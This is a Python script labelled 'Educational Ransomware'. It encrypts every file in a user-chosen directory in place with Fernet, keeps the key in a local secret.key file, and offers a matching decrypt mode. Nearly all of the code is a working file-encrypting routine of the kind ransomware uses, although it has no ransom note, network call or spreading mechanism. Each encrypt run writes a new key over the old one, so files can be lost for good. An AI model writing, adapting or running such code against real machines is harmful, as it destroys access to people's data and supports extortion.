
import os
from cryptography.fernet import Fernet 

# Generate and save a key
def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)
    return key

# Load the previously generated key
def load_key():
    return open("secret.key", "rb").read()

# Encrypt a single file
def encrypt_file(file_path, key):
    f = Fernet(key)
    with open(file_path, "rb") as file:
        original = file.read()
    encrypted = f.encrypt(original)
    with open(file_path, "wb") as encrypted_file:
        encrypted_file.write(encrypted)

# Decrypt a single file
def decrypt_file(file_path, key):
    f = Fernet(key)
    with open(file_path, "rb") as file:
        encrypted = file.read()
    decrypted = f.decrypt(encrypted)
    with open(file_path, "wb") as decrypted_file:
        decrypted_file.write(decrypted)

# Encrypt all files in a directory
def encrypt_directory(directory, key):
    for filename in os.listdir(directory):
        file_path = os.path.join(directory, filename)
        if os.path.isfile(file_path) and filename != "secret.key":
            encrypt_file(file_path, key)
            print(f"[+] Encrypted {filename}")

# Decrypt all files in a directory
def decrypt_directory(directory, key):
    for filename in os.listdir(directory):
        file_path = os.path.join(directory, filename)
        if os.path.isfile(file_path) and filename != "secret.key":
            try:
                decrypt_file(file_path, key)
                print(f"[+] Decrypted {filename}")
            except Exception as e:
                print(f"[!] Failed to decrypt {filename}: {e}")

def main():
    print("Educational Ransomware")
    choice = input("Do you want to (E)ncrypt or (D)ecrypt? ").lower()
    target_dir = input("Enter the directory to target: ").strip()

    if choice == 'e':
        key = generate_key()
        encrypt_directory(target_dir, key)
        print("[*] Encryption complete. Key saved as 'secret.key'.")
    elif choice == 'd':
        try:
            key = load_key()
            decrypt_directory(target_dir, key)
            print("[*] Decryption complete.")
        except FileNotFoundError:
            print("[!] Key file not found.")
    else:
        print("[!] Invalid choice.")

if __name__ == "__main__":
    main()
